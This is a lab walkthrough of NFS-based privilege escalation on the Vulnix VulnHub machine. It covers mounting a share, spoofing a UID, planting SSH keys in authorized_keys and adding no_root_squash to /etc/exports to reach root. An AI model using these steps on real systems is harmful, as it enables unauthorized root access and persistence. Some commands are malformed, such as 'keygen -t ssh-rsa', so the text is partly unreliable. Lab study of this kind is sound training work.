# NFS-Based Privilege Escalation Walkthrough

## Objective

To capture the Trophy.txt flag on the system through the NFS mounted remotely.

## Stage 1: Accessing the remote NFS mount running on Port 2049

### Step 1

- Running a scan to identify open ports running on the system
  ```
  nmap -A -T4 -p- <Target_IP>
  ```
- **Findings:**
  - **Port 22:** OpenSSH 5.9 running
  - **Port 111:** specifies rpc bind
  - **Port 2049:** active with NFS

### Step 2

- Proceeding to lookup options to exploit the NFS mounted on Port 2049
- Display the NFS mount information through:
  ```
  showmount -e <target_ip>
  ```
- Access to the NFS is through user 'Vulnix' and is set by default to `/home/vulnix *`
- Create a new directory and mount the NFS to it:
  ```
  sudo mount -t nfs -o <target_ip>:/home/vulnix /tmp/vulnix_nfs
  ```

### Step 3

- Once mounted, accessing the folders within comes up with a Permission denied error
- This is due to the **'root_squash'** feature: This feature prevents root users on a client machine from accessing the files on the NFS server as a root user
- Therefore the UID is mapped to a non-privileged UID on the server
- On looking up the permissions, the value is assigned as 'nobody'

### Step 4

- After an exhaustive search, a solution to this issue is to specify the version number as 3, which defaults the UID to 2008
- Unmount and remount the NFS through:
  ```
  sudo mount -t nfs -o rw,vers=3 <target_ip>:/home/vulnix vulnix/Mount_privesc
  ```
- Now that the UID is assigned, create a new user with the UID as 2008:
  ```
  sudo adduser -u 2008 vulnix
  ```
- Switch users on the terminal to the new user 'vulnix'
- We can now navigate the file system with read and write permissions

---

## Stage 2: Connect to the NFS server as the newly added user

### Step 1

- Establish an SSH connection to the server
- Create a `.ssh` directory and an `authorized_keys` file, add the RSA public key of the attack box to the list of Authorized keys
- Generating ssh-rsa keys (Public and other):
  ```
  keygen -t ssh-rsa
  ```
- This creates the `id_rsa` and `id_rsa.pub` files, copy the public key into the `authorized_keys` folder:
  ```
  echo "<Public_key_Long_string>" > authorized_keys
  ```

### Step 2

- Login through SSH as user 'vulnix' (UID= 2008):
  ```
  ssh -o 'PubkeyAcceptedKeyTypes +ssh-rsa' -i .ssh/id_rsa vulnix@<target_ip>
  ```
- Using the `sudo -l` command, we find 'vulnix' has access to `/etc/exports` through sudoedit
- Make changes to the `/etc/exports` file by adding `/root (rw,no_root_squash)`
- This makes it possible to access files in the /root directory

### Step 3

- Create a new directory to mount the NFS with the new path and restart the system for changes to take effect
- Mount the NFS back with the path specified as '/root':
  ```
  sudo mount -t nfs -o rw,vers=3 <TargetIP>:/root /Vulnix/vul_root
  ```
- Switch to root user:
  ```
  sudo su
  ```

### Step 4

- To try signing in as root, we perform the same steps as previously to setup and establish an SSH connection through root:
  ```
  mkdir .ssh && ssh-keygen -t ssh-rsa
  ```
- SSH into the file system as root:
  ```
  ssh -o 'PubkeyAcceptedKeyTypes +ssh-rsa' -i .ssh/id_rsa root@<target_IP>
  ```

---

## References

- https://medium.com/@mr.tripathy/hacklab-vulnix-vulnhub-08892493c24d
- https://medium.com/@ivandano77/vulnix-writeup-vulnhub-intermediate-machine-2a7ddb0cb4c5
